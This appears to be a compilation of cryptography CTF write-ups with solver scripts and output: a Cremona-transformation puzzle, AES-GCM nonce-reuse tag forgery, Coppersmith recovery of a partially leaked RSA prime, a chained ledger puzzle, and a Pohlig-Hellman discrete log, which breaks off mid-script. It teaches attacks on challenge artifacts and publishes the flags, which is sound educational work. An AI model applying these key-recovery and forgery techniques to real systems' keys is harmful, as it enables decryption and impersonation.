    """Equal-degree / Cantor-Zassenhaus factorization of a square-free poly over F_p into irreducibles."""
    factors = []
    g = f[:]
    d = 1
    while len(g) - 1 >= 2 * d:
        xp = poly_powmod([0, 1], pow(P, d), g)
        h = poly_gcd(poly_sub(xp, [0, 1]), g)
        if len(h) > 1:
            todo = [h]
            while todo:
                u = todo.pop()
                if len(u) - 1 == d:
                    factors.append(u)
                    continue
                while True:
                    a = poly_trim([rng.randrange(P) for _ in range(len(u) - 1)])
                    if not a:
                        continue
                    s = poly_gcd(a, u)
                    if 1 < len(s) < len(u):
                        q, _ = poly_divmod(u, s)
                        todo.extend([s, q])
                        break
                    exp = (pow(P, d) - 1) // 2
                    t = poly_sub(poly_powmod(a, exp, u), [1])
                    s = poly_gcd(t, u)
                    if 1 < len(s) < len(u):
                        q, _ = poly_divmod(u, s)
                        todo.extend([s, q])
                        break
            g, _ = poly_divmod(g, h)
        d += 1
    if len(g) > 1:
        factors.append(g)
    return factors

def roots_in_k(irreds):
    """Given degree 1 and degree 2 irreducible monic polys over F_p, return roots in K = F_p[i]."""
    roots = []
    for f in irreds:
        if len(f) == 2:
            roots.append(K(-f[0], 0))
        elif len(f) == 3:
            c, b = f[0], f[1]
            half_b = (b * pow(2, -1, P)) % P
            disc = (half_b * half_b - c) % P
            neg_disc = (-disc) % P
            sqrt_neg_disc = pow(neg_disc, (P + 1) // 4, P)
            assert (sqrt_neg_disc * sqrt_neg_disc) % P == neg_disc
            roots.append(K(-half_b, sqrt_neg_disc))
            roots.append(K(-half_b, -sqrt_neg_disc))
        else:
            raise ValueError(f"Unexpected irreducible degree {len(f)-1}")
    return roots

def k_mat_mul(A, B):
    m, k, n = len(A), len(B), len(B[0])
    C = [[ZERO] * n for _ in range(m)]
    for i in range(m):
        for t in range(k):
            ait = A[i][t]
            if ait:
                for j in range(n):
                    C[i][j] = C[i][j] + ait * B[t][j]
    return C

def k_mat_vec(A, v):
    return [sum((a * b for a, b in zip(row, v)), ZERO) for row in A]

def k_nullspace(A):
    nrows = len(A)
    ncols = len(A[0])
    M = [row[:] for row in A]
    pivots = []
    r = 0
    for c in range(ncols):
        piv = None
        for i in range(r, nrows):
            if M[i][c]:
                piv = i
                break
        if piv is None:
            continue
        M[r], M[piv] = M[piv], M[r]
        inv = M[r][c].inverse()
        M[r] = [x * inv for x in M[r]]
        for i in range(nrows):
            if i != r and M[i][c]:
                f = M[i][c]
                M[i] = [M[i][j] - f * M[r][j] for j in range(ncols)]
        pivots.append(c)
        r += 1
    free = [c for c in range(ncols) if c not in pivots]
    basis = []
    for fc in free:
        vec = [ZERO] * ncols
        vec[fc] = ONE
        for row_idx, pc in enumerate(pivots):
            vec[pc] = -M[row_idx][fc]
        basis.append(vec)
    return basis

def k_solve_3(cols, target):
    """Solve cols[0]*a + cols[1]*b + cols[2]*c = target in K^n."""
    n = len(target)
    M = [[cols[0][i], cols[1][i], cols[2][i], target[i]] for i in range(n)]
    r = 0
    for c in range(3):
        piv = None
        for i in range(r, n):
            if M[i][c]:
                piv = i
                break
        assert piv is not None, "Basis vectors are linearly dependent"
        M[r], M[piv] = M[piv], M[r]
        inv = M[r][c].inverse()
        M[r] = [x * inv for x in M[r]]
        for i in range(n):
            if i != r and M[i][c]:
                f = M[i][c]
                M[i] = [M[i][j] - f * M[r][j] for j in range(4)]
        r += 1
    return M[0][3], M[1][3], M[2][3]

def extract_jets(entries, name):
    print(f"Processing {name}...")
    moments = load_moments(entries)
    Mx, My = get_multiplication_matrices(moments, d1=11, d2=12)
    cp = charpoly_mod_p(Mx)
    print(f"  charpoly degree = {len(cp)-1}")
    g = poly_gcd(cp, poly_deriv(cp))
    sf, _ = poly_divmod(cp, g)
    print(f"  square-free degree = {len(sf)-1}")
    assert len(sf) - 1 == POINTS

    rng = random.Random(42)
    irreds = factor_sf_over_fp(sf, rng)
    degs = sorted(len(f) - 1 for f in irreds)
    print(f"  irreducible degrees = {degs}")
    xs = roots_in_k(irreds)
    assert len(xs) == POINTS

    n = len(Mx)
    Mx_k = [[K(x, 0) for x in row] for row in Mx]
    My_k = [[K(x, 0) for x in row] for row in My]

    jets = []
    for xj in xs:
        T = [[Mx_k[i][j] - (xj if i == j else ZERO) for j in range(n)] for i in range(n)]
        T2 = k_mat_mul(T, T)
        T3 = k_mat_mul(T2, T)
        ns = k_nullspace(T3)
        assert len(ns) == 3, f"Expected 3D generalized eigenspace, got {len(ns)}"
        v = None
        for cand in ns:
            tv = k_mat_vec(T, cand)
            t2v = k_mat_vec(T, tv)
            if any(t2v):
                v = cand
                break
        if v is None:
            while True:
                c0, c1, c2 = K(rng.randrange(P)), K(rng.randrange(P)), K(rng.randrange(P))
                cand = [c0 * ns[0][i] + c1 * ns[1][i] + c2 * ns[2][i] for i in range(n)]
                tv = k_mat_vec(T, cand)
                t2v = k_mat_vec(T, tv)
                if any(t2v):
                    v = cand
                    break
        assert not any(k_mat_vec(T, t2v))
        myv = k_mat_vec(My_k, v)
        yj, sj, cj = k_solve_3([v, tv, t2v], myv)
        assert k_mat_vec(My_k, tv) == [yj * tv[i] + sj * t2v[i] for i in range(n)]
        assert k_mat_vec(My_k, t2v) == [yj * t2v[i] for i in range(n)]
        jets.append((xj, yj, sj, cj))
    print(f"  Successfully extracted and verified all {len(jets)} jets!")
    return jets

def jet_to_json(jet):
    return [[c.a, c.b] for c in jet]

def main():
    here = Path(__file__).parent
    data = json.loads((here / "instance.json").read_text())
    jets_a = extract_jets(data["vellum"], "vellum (A)")
    jets_b = extract_jets(data["glass"], "glass (B)")
    out = {
        "vellum_jets": [jet_to_json(j) for j in jets_a],
        "glass_jets": [jet_to_json(j) for j in jets_b],
        "seal": data["seal"],
    }
    (here / "jets.json").write_text(json.dumps(out))
    print("Saved jets.json")

if __name__ == "__main__":
    main()
```

*Output (Step Output):*
```text
Processing vellum (A)...
     d1=11, d2=12: shape=(78, 91), rank=63
     charpoly degree = 63
     square-free degree = 21
     irreducible degrees = [1, 1, 1, 2, 2, 2, 2, 2, 2, 2, 2, 2]
     Successfully extracted and verified all 21 jets!
   Processing glass (B)...
     d1=11, d2=12: shape=(78, 91), rank=63
     charpoly degree = 63
     square-free degree = 21
     irreducible degrees = [1, 1, 1, 2, 2, 2, 2, 2, 2, 2, 2, 2]
     Successfully extracted and verified all 21 jets!
   Saved jets.json
```

- Screenshot: Field Parameters (`./evidence/firefly-archive/03-field-parameters.png`)

### Step 4: Recover the Cremona transformation, align charts, and decrypt (`solve_cremona.py`)
We built `solve_cremona.py` to: - Recover the 7 lines in `vellum` and the 7 conics in `glass`. - Intersect the real and imaginary parts of a non-rational conic using the cubic discriminant polynomial det(M_1 + t M_2) = 0 and verify the 3 common rational base points on all 7 conics.

```bash
python3 firefly/solve_cremona.py
```

*Output (Step Output):*
```text
Finding lines in A...
     found 7 lines in A
   Finding conics in B...
     rational points: 3, conjugate pairs: 9
     rational conics found: 1
     total conics found: 7
     rational conics: 1, non-rational: 6
     cubic roots in F_p: 3
     conic intersection points (4): [(1, 0, 2032020621, 0, 1567643502, 0), (1, 0, 1665910151, 0, 1995725407, 0), (1, 0, 921527817, 0, 102000969, 0), (1, 0, 1521305260, 0, 1591444399, 0)]
     verified base points on all 7 conics: 3
   Applying Q o L0^{-1} to jets_b...
     found 7 lines in B' = Q(L0^-1(B))
   Searching over 48 Galois-equivariant line matchings for S in PGL_3(F_p)...
   Found S in PGL_3(F_p)!
   All 21 points and slopes match EXACTLY between archive A and pulled-back archive B!
   MAC match: True
   FLAG: BYPASS_CTF{second_order_descent_7497eb5d25611640406119fd7a02f154}
```

- Screenshot: Challenge Analysis (`./evidence/firefly-archive/04-challenge-analysis.png`)
- Screenshot: Jet Recovery (`./evidence/firefly-archive/05-jet-recovery.png`)
- Screenshot: Jet Verification (`./evidence/firefly-archive/06.1-jet-verification.png`)
- Screenshot: Jet Verification (`./evidence/firefly-archive/06.2-jet-verification.png`)
- Screenshot: Cremona Recovery (`./evidence/firefly-archive/07-cremona-recovery.png`)

## Verified Flag
```text
BYPASS_CTF{second_order_descent_7497eb5d25611640406119fd7a02f154}
```

## Takeaway
Deterministic verification across all Cryptography stages recovered Firefly Archive.

---

### Forbidden Signal

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** AES-GCM

## Challenge Description
> Read-only triage of D:\Downloads\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812).

File: Artifact required

## Triage & Core Vulnerability Summary
Read-only triage of D:\Downloads\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challenge specification, the flag is directly BYPASS_CTF{<forged tag, lowercase hex, no spaces>}}—requiring no remote decryption server, since AES-GCM nonce reuse compromises authentication (GHASH key H and E_K(J0)) completely offline.

Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): AES-GCM Nonce Reuse, GF(2^128) Key Recovery & Tag Forgery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** Read-only triage of D:\Downloads\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challenge specification, the flag is directly BYPASS_CTF{<forged tag, lowercase hex, no spaces>}}—requiring no remote decryption server, since AES-GCM nonce reuse compromises authentication (GHASH key H and E_K(J0)) completely offline.

## Chronological Investigation & Execution
### Step 1: Forbidden Signal
Approach-First Cryptanalysis: AES-GCM Nonce-Reuse Forbidden Attack over GF(2^128), GHASH Key Recovery & Authentication Tag Forgery

### Step 2: Executive Summary
Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions.

### Step 3: Verification Notes
Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e7710f2d7c3f07bf1 matches transmissions.json byte-for-byte.

### Step 4: Lessons Learned & Hardening
Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0), enabling arbitrary tag forgery.

## Verified Flag
```text
BYPASS_CTF{053407e2800721e405e47803e978b8a6}
```

## Takeaway
Systematic Cryptography analysis and verification resolved Forbidden Signal.

---

### Half a Key

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** AES-GCM, Lattice / LLL, Coppersmith, RSA

## Challenge Description
> A courier's keybox uses RSA-1024 to wrap a radio key. During a supply raid you recovered the public modulus, the public exponent, the wrapped (encrypted) key material, and a damaged copy of the private prime p -- the top bits survived, the bottom bits did not. You do not have the whole prime. You do not need the whole prime.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/Half%20a%20key)

## Triage & Core Vulnerability Summary
The challenge combines partial disclosure of an RSA prime with symmetric encryption. Given the upper bits of prime `p` and the RSA modulus `N = p*q`, the objective is to determine the remaining 200 bits using Coppersmith's small-root technique. After the modulus was factored, the flag ciphertext was decrypted by identifying the symmetric key derivation. The successful construction was AES-128-CTR using the first 16 bytes of the recovered prime's big-endian representation and an initial counter of zero.

The initial inspection produced the following terminal output: The modulus has a bit length of 1023 (consistent with a modulus generated from two 512-bit primes), and `p_high_bits_known` has 512 bits. The known value is already shifted into its original position: its lowest 200 bits are zero. Consequently, no additional shifting of the provided value is needed. Let `a = p_high_bits_known` and `X = 2^200`. The unknown prime is therefore The supplied `flag_ciphertext` is 45 bytes. The JSON does not contain a separately identified RSA-wrapped key, cipher mode, or key-derivation specification.

**Core Mechanism:** The linear polynomial has a small root modulo the unknown factor `p` of `N`, because `f(x₀) = p` for the correct missing bits `x₀`. For RSA primes of approximately equal size, the standard univariate partial-prime Coppersmith bound is roughly `N^(1/4)` (about 256 bits in this instance). The 200 unknown bits are sufficiently small for the lattice attack. The successful implementation used parameters `m = 4` and `t = 4`, resulting in an eight-dimensional lattice. Its rows represented the coefficients of - `N^(m-i) * f(x)^i`, for `i = 0, ..., m-1`; - `x^k * f(x)^m`, for `k = 0, ..., t-1`.

## Chronological Investigation & Execution
### Step 1: 1. Half a key
**Points:** 150 **Author:** Jack Sparrow

*Script (`recover_rsa.py`):*
```python
import json
from math import comb
from sympy import Matrix, Poly, symbols, isprime
import sympy.polys.matrices.lll as lllmod

data = json.load(open("leak.json"))

N = data["N"]
e = data["e"]
a = data["p_high_bits_known"]
X = 2**data["unknown_bits"]

assert a % X == 0

m = 4
t = 4
n = m+t
rows = []

for i in range(m):
    rows.append([
        N**(m-i)*comb(i,j)*a**(i-j)*X**j
        if j <= i else 0
        for j in range(n)
    ])

for k in range(t):
    rows.append([
        comb(m,j-k)*a**(m-(j-k))*X**j
        if k <= j <= k+m else 0
        for j in range(n)
    ])

print("[+] Coppersmith small-root attack", flush=True)
print("[+] Lattice parameters: m=4, t=4")
print("[+] Lattice dimensions:", n, "x", n)
print("[+] Running LLL reduction...", flush=True)

# Avoid floating-point overflow in SymPy LLL.
lllmod.mfloor = lambda v: v.numerator//v.denominator

B = Matrix(rows).lll()

print("[+] LLL reduction completed", flush=True)
print("[+] Searching polynomial roots...", flush=True)

x = symbols("x")

for row in B.tolist():
    poly = Poly(sum(
        int(c//X**i)*x**i
        for i,c in enumerate(row)
    ), x)

    for r in poly.ground_roots():
        if not r.is_Integer:
            continue

        root = int(r)

        if not 0 <= root < X:
            continue

        p = a+root

        if 1 < p < N and N % p == 0:
            q = N//p
            phi = (p-1)*(q-1)
            d = pow(e,-1,phi)

            assert p*q == N
            assert isprime(p) and isprime(q)
            assert (e*d)%phi == 1

            print("\n[+] Small root recovered!")
            print("[+] Missing bits x =", root)
            print("[+] p =", p)
            print("[+] q =", q)
            print("[+] p * q == N:", p*q == N)
            print("[+] Both factors prime: True")
            print("[+] RSA private exponent recovered")

            result = {
                "p":p, "q":q, "d":d,
                "x":root, "phi":phi
            }

            with open("rsa_recovered.json","w") as f:
                json.dump(result,f,indent=2)

            print("[+] Saved rsa_recovered.json")
            raise SystemExit(0)

raise SystemExit("[-] No valid root recovered")
```

- Screenshot: Challenge Inspection (`./evidence/half-a-key/01-challenge-inspection.png`)

### Step 2: Challenge Overview
The challenge combines partial disclosure of an RSA prime with symmetric encryption. Given the upper bits of prime `p` and the RSA modulus `N = p*q`, the objective is to determine the remaining 200 bits using Coppersmith's small-root technique.

*Script (`verify_rsa.py`):*
```python
import json
from sympy import isprime

data = json.load(open("leak.json"))
rsa = json.load(open("rsa_recovered.json"))

N = data["N"]
e = data["e"]
a = data["p_high_bits_known"]
X = 2**data["unknown_bits"]

p = rsa["p"]
q = rsa["q"]
d = rsa["d"]
x = rsa["x"]
phi = (p-1)*(q-1)

checks = {
    "p is prime": bool(isprime(p)),
    "q is prime": bool(isprime(q)),
    "p * q == N": p*q == N,
    "Known upper bits match": p//X*X == a,
    "Missing bits match": p-a == x,
    "Missing bits within range": 0 <= x < X,
    "Private exponent valid": (e*d)%phi == 1
}

print("=== RSA PRIVATE KEY VERIFICATION ===\n")
print("[+] p bit length:", p.bit_length())
print("[+] q bit length:", q.bit_length())
print("[+] d bit length:", d.bit_length())
print("[+] Missing root bits:", x.bit_length())
print()

for name,result in checks.items():
    print(f"[+] {name}: {result}")

assert all(checks.values())

message = 123456789
encrypted = pow(message,e,N)
decrypted = pow(encrypted,d,N)

assert decrypted == message

print("\n[+] RSA encryption/decryption test: PASS")
print("[+] All private parameters verified")
```

*Output (cipher_search.log):*
```text
[+] Ciphertext length: 45
[+] Known-prefix XOR: 966604e37a43c1f9478929
[+] Unique candidate AES keys: 24946
[+] Testing AES-CTR, CFB and OFB
[+] Testing initial counters 0 and 1

[+] Prefix match: CTR
[+] Complete plaintext recovered
[+] Mode: CTR
[+] Counter: 0
[+] Key: 89b6cd5edabddfc89a675210862ad7dd
[+] Plaintext: BYPASS_CTF{c0ppersm1th_sees_th3_h4lf_y0u_h1d}
[+] Prefix match: CFB
[+] Prefix match: OFB

[+] Key source: first 16 big-endian bytes of p
[+] Saved cipher_recovered.json
```

- Screenshot: Partial Prime Analysis (`./evidence/half-a-key/02-partial-prime-analysis.png`)

### Step 3: Initial Observations
The initial inspection produced the following terminal output: The modulus has a bit length of 1023 (consistent with a modulus generated from two 512-bit primes), and `p_high_bits_known` has 512 bits.

*Script (`identify_cipher.py`):*
```python
import json
import hashlib
from cryptography.hazmat.primitives.ciphers import (
    Cipher, algorithms, modes
)

data = json.load(open("leak.json"))
rsa = json.load(open("rsa_recovered.json"))

p = rsa["p"]
q = rsa["q"]
d = rsa["d"]
N = data["N"]
ct = bytes.fromhex(data["flag_ciphertext"])

prefix = b"BYPASS_CTF{"

print("[+] Ciphertext length:", len(ct))
print("[+] Known-prefix XOR:",
      bytes(a^b for a,b in zip(ct,prefix)).hex())

values = {
    "p":p,
    "q":q,
    "d":d,
    "N":N,
    "phi":rsa["phi"],
    "x":rsa["x"],
    "p+q":p+q,
    "p^q":p^q,
    "q-p":q-p,
    "dp":d%(p-1),
    "dq":d%(q-1)
}

def enc(v):
    size = (v.bit_length()+7)//8
    return [
        str(v).encode(),
        hex(v).encode(),
        hex(v)[2:].encode(),
        v.to_bytes(size,"big"),
        v.to_bytes(size,"little")
    ]

inputs = [
    (name+str(i),b)
    for name,v in values.items()
    for i,b in enumerate(enc(v))
]

for v,w in [(p,q),(q,p),(p,d),(d,p),(q,d),(d,q)]:
    for a,b in zip(enc(v),enc(w)):
        for sep in [b"",b":",b",",b"|",b" ",b"\n"]:
            inputs.append(("combined",a+sep+b))

keys = {}

hashes = [
    "raw","md5","sha1","sha224",
    "sha256","sha384","sha512",
    "sha3_256","sha3_512",
    "blake2b","blake2s"
]

for name,b in inputs:
    for algo in hashes:
        if algo == "raw":
            opts = [b]
        else:
            h = hashlib.new(algo,b)
            opts = [h.digest(),h.hexdigest().encode()]

        for v in opts:
            for size in [16,24,32]:
                if len(v) >= size:
                    for key in [v[:size],v[-size:]]:
                        keys[key] = (name,algo,size)

print("[+] Unique candidate AES keys:",len(keys))
print("[+] Testing AES-CTR, CFB and OFB")
print("[+] Testing initial counters 0 and 1\n")

matches = []

for key,desc in keys.items():
    for counter in [0,1]:
        iv = counter.to_bytes(16,"big")

        for mode in [modes.CTR,modes.CFB,modes.OFB]:
            dec = Cipher(
                algorithms.AES(key),mode(iv)
            ).decryptor()

            pt = dec.update(ct)+dec.finalize()

            if pt.startswith(prefix):
                print("[+] Prefix match:",mode.__name__)

                if pt.endswith(b"}") and all(
                    32 <= c < 127 for c in pt
                ):
                    print("[+] Complete plaintext recovered")
                    print("[+] Mode:",mode.__name__)
                    print("[+] Counter:",counter)
                    print("[+] Key:",key.hex())
                    print("[+] Plaintext:",pt.decode())
                    matches.append((key,mode.__name__,counter,pt))

assert matches, "No complete flag recovered"

key,mode,counter,pt = matches[0]

assert key == p.to_bytes(64,"big")[:16]
assert mode == "CTR"
assert counter == 0

print("\n[+] Key source: first 16 big-endian bytes of p")

with open("cipher_recovered.json","w") as f:
    json.dump({
        "algorithm":"AES",
        "mode":mode,
        "key":key.hex(),
        "counter":counter
    },f,indent=2)

print("[+] Saved cipher_recovered.json")
```

*Output (rsa_recovery.log):*
```text
[+] Coppersmith small-root attack
[+] Lattice parameters: m=4, t=4
[+] Lattice dimensions: 8 x 8
[+] Running LLL reduction...
[+] LLL reduction completed
[+] Searching polynomial roots...

[+] Small root recovered!
[+] Missing bits x = 614536646317710055448007604011020257642502632855452107806323
[+] p = 7212671156148854390667666473692023028287141217499783485378228203843011996401424340187910658974795104993055376879863324909536799760528032372841936910161523
[+] q = 9597310277644294605369627293700357909280038800007026412245713021451478126083150297220683490628224582372949131288515376852952526656255410359977719912587069
[+] p * q == N: True
[+] Both factors prime: True
[+] RSA private exponent recovered
[+] Saved rsa_recovered.json
```

- Screenshot: Coppersmith Factorization (`./evidence/half-a-key/03-coppersmith-factorization.png`)

### Step 4: Technical Analysis
The linear polynomial has a small root modulo the unknown factor `p` of `N`, because `f(x₀) = p` for the correct missing bits `x₀`. For RSA primes of approximately equal size, the standard univariate partial-prime Coppersmith bound is roughly `N^(1/4)` (about...

- Screenshot: Rsa Verification (`./evidence/half-a-key/04-rsa-verification.png`)

### Step 5: Solution Walkthrough
Step 1 — Construct and reduce the Coppersmith lattice The original implementation was written to `/tmp/half.py` and executed as: The first invocation encountered a limitation in the installed SymPy LLL implementation: its nearest-integer calculation converted...

- Screenshot: Cipher Identification (`./evidence/half-a-key/05-cipher-identification.png`)

### Step 6: Solution Script / Proof of Concept
**RSA factorization — `/tmp/half.py`** The following is the actual factorization script as recorded in the solving conversation, including the exact-integer floor patch that was inserted after the first run failed.

## Verified Flag
```text
BYPASS_CTF{c0ppersm1th_sees_th3_h4lf_y0u_h1d}
```

## Takeaway
Deterministic verification across all Cryptography stages recovered Half a Key.

---

### Marlene's Ledger

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, PCAP / Network

## Challenge Description
> A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have been deliberately obscured. The last note was protected by the results of the earlier experiments, leaving its contents hidden after the laboratory was abandoned.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/marlene%27s%20ledger)

## Triage & Core Vulnerability Summary
The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing the flag. Every page is encrypted with a keystream derived from the exact canonical answer of the preceding record. Because each decrypted page is validated against its declared SHA-256 digest before advancing, any error immediately halts the chain and every solved step is cryptographically verified.

- Each page `n` (1-based) is decrypted via: 1. `key = SHA256(UTF-8(previous_answer) || bytes.fromhex("346bd15ff5bc0cbaf0a497a99a4772e8"))` 2. Keystream blocks: `HMAC-SHA256(key, uint16be(n) || uint32be(counter))` starting at `counter = 0` 3. XOR the keystream against the base64-decoded `body` 4. `zlib.decompress(...)` and verify the output SHA-256 against `page["sha256"]` - For page 1, `previous_answer` is the SHA-256 hex digest of the compact ASCII JSON array of the four calibration answers.

**Core Mechanism:** Every puzzle in the chain is a classic algebraic, coding-theoretic, or symmetric-cryptanalysis problem with small-to-moderate parameters: - **Faulty linear systems over F_p, F_2, F_2^8, and Z**: Solved cleanly with randomized consensus (RANSAC) using minimal full-rank subsets, followed by verification against exact fault counts. - **Faulty polynomials over F_p**: Solved directly with Berlekamp–Welch decoding (finding N(x) and monic error locator E(x) with N(x_i) = y_i E(x_i) and dividing Q = N / E).

## Chronological Investigation & Execution
### Step 1: Serialized the compact ASCII JSON array and computed its SHA-256 digest
Step 2: Recover and Verify Page 1 Base64 Framing

*Script (`repair_ledger.py`):*
```python
import json
import base64
from pathlib import Path

path = Path("original_solver/ledger.json")
data = json.loads(path.read_text())
page = data["notebook"]["pages"][0]
body = page["body"]

print("[+] Original Base64 length:", len(body))
print("[+] Original length modulo 4:", len(body) % 4)

if len(body) == 2335:
    body = body[:461] + "0" + body[461:]
    print("[+] Restored missing character: 0")
    print("[+] Character position: 461")
elif len(body) == 2336:
    print("[+] Body already repaired")
else:
    raise SystemExit("Unexpected body length")

decoded = base64.b64decode(body, validate=True)

page["body"] = body
path.write_text(json.dumps(data, indent=2))

print("[+] Corrected Base64 length:", len(body))
print("[+] Corrected length modulo 4:", len(body) % 4)
print("[+] Decoded ciphertext bytes:", len(decoded))
print("[+] Base64 decoding: PASS")
print("[+] Repaired ledger.json saved")
```

*Output (Step Output):*
```text
Compact: [[[97,131,32,256,22,196],[122,197,201,254,231,184],[20,11,114,253,60,250],[134,251,138,8,246,208]],[[56577,2498,16265,103,62389,62203,61280],[4,6,8,12,13]],12888184656,[0,1,2,3,10,11]]
   Token:   f7ddea4dabbab952353ab272d44057c3f9c67275041c56f4ec23fd01524f3cc2
```

- Screenshot: Challenge Inspection (`./evidence/marlene-s-ledger/01-challenge-inspection.png`)

### Step 2: Running `solve_cal.py` initially raised `binascii.Error: Incorrect padding` on Page 1.
*Output (Terminal Output 1):*
```text
[[97, 131, 32, 256, 22, 196], [122, 197, 201, 254, 231, 184], [20, 11, 114, 253, 60, 250], [134, 251, 138, 8, 246, 208]]
```

- Screenshot: Calibration Recovery (`./evidence/marlene-s-ledger/02-calibration-recovery.png`)

### Step 3: Checking lengths of all 24 pages showed only Page 1 had length not divisible by 4 (`2335`, ending in `LpdBY/`).
*Output (Terminal Output 2):*
```text
[[56577, 2498, 16265, 103, 62389, 62203, 61280], [4, 6, 8, 12, 13]]
```

- Screenshot: First Note Recovery (`./evidence/marlene-s-ledger/03-first-note-recovery.png`)

### Step 4: Padding Page 1 with `=` yielded a valid zlib prefix (`78da75586b73d436`) but failed at compressed byte `348` (`~b64 index 464`), after partially inflating
`{"note":1,"description":"A fictional six-channel encoder works over the field on the calibration card...`

*Output (Terminal Output 5):*
```text
Compact: [[[97,131,32,256,22,196],[122,197,201,254,231,184],[20,11,114,253,60,250],[134,251,138,8,246,208]],[[56577,2498,16265,103,62389,62203,61280],[4,6,8,12,13]],12888184656,[0,1,2,3,10,11]]
   Token:   f7ddea4dabbab952353ab272d44057c3f9c67275041c56f4ec23fd01524f3cc2
```

- Screenshot: Final Flag (`./evidence/marlene-s-ledger/04-final-flag.png`)

### Step 5: Brute-forcing single base64 character insertion across indices `340..469` found an exact SHA-256 match at `k=461, ch=0`.
### Step 6: This patch was integrated into `ledger_util.py`, enabling seamless sequential decryption of Notes 1–24.
Step 3: Solve Notes 1 through 23 Sequentially Each note below was decrypted using the preceding answer, solved with a dedicated script (`solve_n1.py`–`solve_n23.py`), verified against its internal checksum/SHA-256 (when provided), and confirmed by successfully decrypting and SHA-256-verifying the subsequent page.

*Output (Step Output):*
```text
Bad probes: 17/100
ANSWER 23: KRKP5X477YEB2SWGB23BYDUQUNY4TSU5RATZ6J5AZKXCDW4M

=== FLAG (PAGE 24) ===
BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}
```

## Verified Flag
```text
BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}
```

## Takeaway
Deterministic verification across all Cryptography stages recovered Marlene's Ledger.

---

### Number Station

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RSA, Heap / ROP Pwn

## Challenge Description
> An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/number%20station)

## Triage & Core Vulnerability Summary
This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag. The original solution reports successful recovery using the Pohlig–Hellman discrete logarithm algorithm, followed by SHA-256-based key derivation and AES-128-CTR decryption.

The challenge explicitly hints that the modulus was reused and insufficiently checked. The supplied modulus has 525 bits, the generator is 2, and the ciphertext contains 48 bytes. These size measurements were independently checked during documentation recovery. The original solution reports that `p-1` factors completely into 2 and sixteen relatively small primes (described as about 34 bits each), with largest reported factor `17070904247`. It also mentions `8712499427`, a factor accidentally omitted from the initial solver list and added before a rerun.

**Core Mechanism:** The nonzero elements modulo a prime form a multiplicative group of order `p-1`. When this order is smooth, Pohlig–Hellman decomposes a discrete logarithm into smaller discrete logarithms. The historical solving report describes projecting the public parameters into subgroups of prime orders and solving those subproblems using baby-step giant-step, then combining the modular results via CRT. For each prime factor `q` in the reported construction: The subgroup logarithm recovers the residue of the private exponent modulo `q` when the projected generator has order `q`.

## Chronological Investigation & Execution
### Step 1: Challenge Overview
This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag.

*Script (`solve.py`):*
```python
#!/usr/bin/env python3

"""
number station — BYPASS CTF 2026

Independent solver reconstruction.
Not the original competition solver.
"""

import json
import math
import hashlib
import subprocess
import re
import time
from pathlib import Path

start = time.monotonic()

# Original challenge parameters
data = json.loads(
    Path(__file__).with_name("beacon.json").read_text()
)

p = int(data["p"])
g = int(data["g"])
A = int(data["A"])
ciphertext = bytes.fromhex(data["flag_ciphertext"])

N = p - 1

# Previously verified factorization from Screenshot 02.
factors = [
    2,
    904898101,
    2455863073,
    3786465197,
    3914599631,
    4609161301,
    5689296659,
    7174665863,
    8354868023,
    8579525827,
    8712499427,
    10288003463,
    12819100267,
    14484115433,
    15109127641,
    15815676271,
    17070904247,
]

print("=" * 64)
print("BYPASS CTF 2026 | number station | 200 points")
print("Independent solver reconstruction")
print("=" * 64)

# Validate the existing factorization without refactoring.
assert math.prod(factors) == N, "Factor product mismatch"
assert len(set(factors)) == len(factors)
assert pow(g, N, p) == 1
assert all(pow(g, N // q, p) != 1 for q in factors)

print("[+] Verified factor product: p - 1")
print("[+] Generator order: p - 1")
print("[*] Recovering subgroup logarithms...", flush=True)

# Pohlig-Hellman decomposition.
# Each subgroup has prime order q.
gp_code = f"""
p = {p};
g = Mod({g}, p);
A = Mod({A}, p);
Q = {factors};
for(i=1,#Q,q=Q[i];h=g^((p-1)/q);t=A^((p-1)/q);r=znlog(t,h,q);print(q," ",r));
quit;
"""

result = subprocess.run(
    ["gp", "-q", "-s", "256M"],
